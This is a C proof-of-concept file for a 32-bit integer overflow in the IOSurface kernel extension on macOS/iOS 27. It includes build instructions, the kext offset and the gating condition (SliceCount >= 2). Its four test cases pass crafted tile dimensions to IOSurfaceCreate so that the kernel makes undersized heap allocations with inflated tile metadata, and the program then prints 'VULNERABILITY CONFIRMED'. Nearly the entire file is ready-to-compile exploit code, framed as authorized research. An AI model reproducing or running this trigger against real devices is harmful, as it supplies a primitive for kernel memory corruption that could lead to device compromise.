/*
 * IOSurface 32-bit Integer Overflow — Proof of Concept
 * =====================================================
 *
 * Vulnerability: 32-bit truncating multiply in IOSurface::init (parse_properties)
 * Location: IOSurface kext, IOSurface::init at approximately +0x7c00 from kext base
 * Affected: macOS 27 / iOS 27 (tested on M1 Max, A17 Pro)
 * Impact: Kernel heap undersized allocation with attacker-controlled metadata
 *
 * The compressed tile validation path performs:
 *   w9 = (uint32_t)(WidthInCompressedTiles * HeightInCompressedTiles)  // TRUNCATED
 *   w9 = (uint32_t)(w9 * BytesPerTileData)                            // TRUNCATED
 *   if (footprint < w9) reject;
 *
 * By choosing tile dimensions whose product overflows 32 bits, the validation
 * check passes with a small footprint value, while the kernel stores the
 * full (large) tile dimensions in the plane descriptor.
 *
 * Gate: IOSurfaceSliceCount must be >= 2 to reach the vulnerable code path.
 *
 * Result: The kernel creates an IOSurface with:
 *   - Actual allocation: small (based on base surface dimensions)
 *   - Stored tile metadata: claims billions of bytes of tile data
 *   - Any kernel/GPU code that trusts the tile metadata to compute
 *     buffer offsets or DMA sizes will access memory past the allocation
 *
 * Build: clang -O2 -framework IOSurface -framework CoreFoundation \
 *        -o iosurface_overflow_poc iosurface_overflow_poc.c
 *
 * This is authorized security research on owned devices.
 */

#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#include <stdio.h>
#include <stdint.h>

static void set_int(CFMutableDictionaryRef d, const char *key, int val) {
    CFDictionarySetValue(d, CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8),
        CFNumberCreate(NULL, kCFNumberIntType, &val));
}

static void set_i64(CFMutableDictionaryRef d, const char *key, long long val) {
    CFDictionarySetValue(d, CFStringCreateWithCString(NULL, key, kCFStringEncodingUTF8),
        CFNumberCreate(NULL, kCFNumberLongLongType, &val));
}

typedef struct {
    const char *name;
    int tilesW;
    int tilesH;
    int bpt;
    long long footprint;
} TestCase;

static void run_test(const TestCase *tc) {
    uint32_t trunc32 = (uint32_t)((uint32_t)tc->tilesW * (uint32_t)tc->tilesH) * (uint32_t)tc->bpt;
    uint64_t real64  = (uint64_t)tc->tilesW * (uint64_t)tc->tilesH * (uint64_t)tc->bpt;

    printf("[%s] tilesW=%d tilesH=%d bpt=%d footprint=%lld\n",
        tc->name, tc->tilesW, tc->tilesH, tc->bpt, tc->footprint);
    printf("  32-bit product: 0x%08x (%u)\n", trunc32, trunc32);
    printf("  64-bit product: 0x%llx (%llu)\n", (unsigned long long)real64, (unsigned long long)real64);
    printf("  Overflow: %s\n", trunc32 != real64 ? "YES" : "no");

    CFMutableDictionaryRef props = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    set_int(props, "IOSurfaceWidth", 64);
    set_int(props, "IOSurfaceHeight", 64);
    set_int(props, "IOSurfaceBytesPerElement", 4);
    set_int(props, "IOSurfacePixelFormat", 0x42475241);

    // Gate: SliceCount >= 2 reaches the vulnerable validation at 0xc0d0
    set_int(props, "IOSurfaceSliceCount", 2);

    CFMutableDictionaryRef pi = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(pi, "IOSurfacePlaneWidthInCompressedTiles", tc->tilesW);
    set_int(pi, "IOSurfacePlaneHeightInCompressedTiles", tc->tilesH);
    set_int(pi, "IOSurfacePlaneBytesPerTileData", tc->bpt);
    set_i64(pi, "IOSurfacePlaneDataRegionBytesPerSlice", tc->footprint);
    set_int(pi, "IOSurfacePlaneCompressedTileWidth", 32);
    set_int(pi, "IOSurfacePlaneCompressedTileHeight", 32);
    set_int(pi, "IOSurfacePlaneWidth", 64);
    set_int(pi, "IOSurfacePlaneHeight", 64);
    set_int(pi, "IOSurfacePlaneBytesPerElement", 4);
    set_int(pi, "IOSurfacePlaneBytesPerRow", 256);

    CFMutableArrayRef arr = CFArrayCreateMutable(NULL, 1, &kCFTypeArrayCallBacks);
    CFArrayAppendValue(arr, pi);
    CFDictionarySetValue(props, CFSTR("IOSurfacePlaneInfo"), arr);

    IOSurfaceRef surf = IOSurfaceCreate(props);
    if (!surf) {
        printf("  Result: REJECTED (surface not created)\n\n");
        CFRelease(props);
        return;
    }

    size_t allocSize = IOSurfaceGetAllocSize(surf);
    printf("  Result: CREATED\n");
    printf("  Kernel alloc size: %zu bytes\n", allocSize);
    printf("  Real tile data needed: %llu bytes\n", (unsigned long long)real64);

    if (real64 > allocSize) {
        printf("  *** UNDERSIZED ALLOCATION: %llu bytes gap ***\n",
            (unsigned long long)(real64 - allocSize));
        printf("  *** VULNERABILITY CONFIRMED ***\n");
    }

    printf("\n");
    CFRelease(surf);
    CFRelease(props);
}

int main(void) {
    setbuf(stdout, NULL);
    printf("IOSurface 32-bit Integer Overflow PoC\n");
    printf("=====================================\n\n");

    TestCase tests[] = {
        {
            .name = "A: 65536*65537 wraps to 65536",
            .tilesW = 65536, .tilesH = 65537, .bpt = 1,
            .footprint = 65536
        },
        {
            .name = "B: 0x10000*0x10000 wraps to 0 (any footprint passes)",
            .tilesW = 0x10000, .tilesH = 0x10000, .bpt = 1,
            .footprint = 1
        },
        {
            .name = "C: 1024*4194305 wraps to 1024",
            .tilesW = 1024, .tilesH = 4194305, .bpt = 1,
            .footprint = 1024
        },
        {
            .name = "D: amplified by bpt=4096",
            .tilesW = 256, .tilesH = 65537, .bpt = 4096,
            .footprint = 4096
        },
    };

    for (int i = 0; i < sizeof(tests)/sizeof(tests[0]); i++) {
        run_test(&tests[i]);
    }

    // Control: without SliceCount, the vulnerable path is NOT reached
    printf("CONTROL: same values without IOSurfaceSliceCount\n");
    CFMutableDictionaryRef ctrl = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(ctrl, "IOSurfaceWidth", 64);
    set_int(ctrl, "IOSurfaceHeight", 64);
    set_int(ctrl, "IOSurfaceBytesPerElement", 4);
    // No SliceCount — skips the compressed tile validation entirely
    CFMutableDictionaryRef cpi = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    set_int(cpi, "IOSurfacePlaneWidthInCompressedTiles", 65536);
    set_int(cpi, "IOSurfacePlaneHeightInCompressedTiles", 65537);
    set_int(cpi, "IOSurfacePlaneBytesPerTileData", 1);
    set_i64(cpi, "IOSurfacePlaneDataRegionBytesPerSlice", 65536);
    set_int(cpi, "IOSurfacePlaneCompressedTileWidth", 32);
    set_int(cpi, "IOSurfacePlaneCompressedTileHeight", 32);
    set_int(cpi, "IOSurfacePlaneWidth", 64);
    set_int(cpi, "IOSurfacePlaneHeight", 64);
    set_int(cpi, "IOSurfacePlaneBytesPerElement", 4);
    set_int(cpi, "IOSurfacePlaneBytesPerRow", 256);
    CFMutableArrayRef ca = CFArrayCreateMutable(NULL, 1, &kCFTypeArrayCallBacks);
    CFArrayAppendValue(ca, cpi);
    CFDictionarySetValue(ctrl, CFSTR("IOSurfacePlaneInfo"), ca);

    IOSurfaceRef cs = IOSurfaceCreate(ctrl);
    printf("  Without SliceCount: %s (alloc=%zu)\n",
        cs ? "created" : "rejected", cs ? IOSurfaceGetAllocSize(cs) : 0);
    if (cs) CFRelease(cs);
    CFRelease(ctrl);

    printf("\nPoC complete.\n");
    return 0;
}
